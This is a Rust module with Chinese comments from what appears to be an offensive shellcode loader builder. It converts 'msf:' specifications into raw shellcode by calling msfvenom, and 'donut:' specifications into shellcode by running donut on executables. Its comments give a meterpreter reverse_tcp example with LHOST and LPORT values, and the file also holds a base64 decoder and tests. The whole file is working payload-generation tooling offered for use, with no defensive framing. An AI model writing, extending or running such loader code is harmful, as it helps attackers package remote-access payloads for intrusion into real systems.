//! 载荷转换层：把「不是 shellcode 的东西」变成 shellcode。
//!
//! 支持两种前缀规格，避免在 GUI 里塞一堆外部命令：
//! - `msf:windows/x64/meterpreter/reverse_tcp LHOST=1.2.3.4 LPORT=4444`
//!   → 调 `msfvenom -p ... -f raw`
//! - `donut:/path/to/app.exe [args]`
//!   → 调 `donut -i ... -o ...`（PE/DLL/.NET → shellcode）
//!
//! 外部工具不存在时返回可执行的修复提示，不静默失败。
//! 已经解析好的 `Vec<u8>` 走 `payload::parse_payload`，这里只负责「生成文件」。

use std::path::Path;
use std::process::Command;

use crate::builder::tools;

pub fn is_spec(spec: &str) -> bool {
    let s = spec.trim();
    s.starts_with("msf:") || s.starts_with("donut:")
}

pub fn resolve(spec: &str, tmp: &Path) -> Result<Vec<u8>, String> {
    let s = spec.trim();
    let out = tmp.join("converted_payload.bin");
    if let Some(rest) = s.strip_prefix("msf:") {
        run_msf(rest, &out)?;
    } else if let Some(rest) = s.strip_prefix("donut:") {
        run_donut(rest, &out)?;
    } else {
        return Err(format!("不是转换规格: {spec}"));
    }
    let data = std::fs::read(&out).map_err(|e| format!("读取转换产物失败: {e}"))?;
    if data.is_empty() {
        return Err("转换产物为空".into());
    }
    Ok(data)
}

fn run_msf(rest: &str, out: &Path) -> Result<(), String> {
    let bin = tools::find(&["msfvenom"]).ok_or_else(|| {
        "未找到 msfvenom：Metasploit 安装后把它加入 PATH，或直接把生成的 raw 文件当 --payload".to_string()
    })?;
    let mut toks = rest.split_whitespace();
    let payload = toks
        .next()
        .ok_or_else(|| "msf: 后面需要 payload 名，例如 msf:windows/x64/meterpreter/reverse_tcp LHOST=1.2.3.4".to_string())?;
    let mut cmd = Command::new(bin);
    cmd.arg("-p").arg(payload);
    for t in toks {
        // 只接受 KEY=VALUE 形式，避免把任意参数塞进 msfvenom
        if !t.contains('=') {
            return Err(format!("msf: 选项必须是 KEY=VALUE 形式: {t}"));
        }
        cmd.arg(t);
    }
    cmd.args(["-f", "raw", "-o"])
        .arg(out)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped());
    let r = cmd.output().map_err(|e| format!("调用 msfvenom 失败: {e}"))?;
    if !r.status.success() {
        return Err(format!(
            "msfvenom 失败:\n{}",
            String::from_utf8_lossy(&r.stderr)
        ));
    }
    Ok(())
}

fn run_donut(rest: &str, out: &Path) -> Result<(), String> {
    let bin = tools::find(&["donut"]).ok_or_else(|| {
        "未找到 donut：https://github.com/TheWover/donut 编译后放入 PATH，或用 --payload 直接给 shellcode".to_string()
    })?;
    let mut toks = rest.split_whitespace();
    let input = toks
        .next()
        .ok_or_else(|| "donut: 后面需要输入文件路径".to_string())?;
    if !Path::new(input).is_file() {
        return Err(format!("donut 输入不存在: {input}"));
    }
    let mut cmd = Command::new(bin);
    cmd.arg("-i").arg(input).arg("-o").arg(out);
    for t in toks {
        cmd.arg(t);
    }
    let r = cmd.output().map_err(|e| format!("调用 donut 失败: {e}"))?;
    if !r.status.success() {
        return Err(format!(
            "donut 失败:\n{}",
            String::from_utf8_lossy(&r.stderr)
        ));
    }
    Ok(())
}

/// 纯文本 base64 判定 + 解码（带长度与字符集约束，避免把普通文本吞掉）。
pub fn decode_base64_text(raw: &[u8]) -> Option<Vec<u8>> {
    let s = std::str::from_utf8(raw).ok()?.trim();
    let compact: String = s.chars().filter(|c| !c.is_whitespace()).collect();
    if compact.len() < 64 || compact.len() % 4 != 0 {
        return None;
    }
    if !compact
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=')
    {
        return None;
    }
    b64_decode(compact.as_bytes())
}

fn b64_val(c: u8) -> Option<u8> {
    match c {
        b'A'..=b'Z' => Some(c - b'A'),
        b'a'..=b'z' => Some(c - b'a' + 26),
        b'0'..=b'9' => Some(c - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

pub fn b64_decode(s: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 4 * 3);
    let mut acc: u32 = 0;
    let mut bits = 0u32;
    for &c in s {
        if c == b'=' {
            break;
        }
        let v = b64_val(c)? as u32;
        acc = (acc << 6) | v;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn spec_detection() {
        assert!(is_spec("msf:windows/x64/calc"));
        assert!(is_spec("donut:/tmp/a.exe"));
        assert!(!is_spec("/tmp/a.bin"));
        assert!(!is_spec("windows/x64/calc"));
    }

    #[test]
    fn base64_roundtrip() {
        let data = b"hello macloader payload";
        let enc = "aGVsbG8gbWFjbG9hZGVyIHBheWxvYWQ=";
        assert_eq!(b64_decode(enc.as_bytes()).unwrap(), data);
    }

    #[test]
    fn rejects_short_or_nonbase64() {
        assert!(decode_base64_text(b"abcd").is_none());
        let junk = "x".repeat(80);
        assert!(decode_base64_text(junk.as_bytes()).is_some()); // 全 x 是合法 base64 字符
        let words = "this is not base64 at all, it has spaces and punctuation!!!";
        assert!(decode_base64_text(words.as_bytes()).is_none());
    }
}
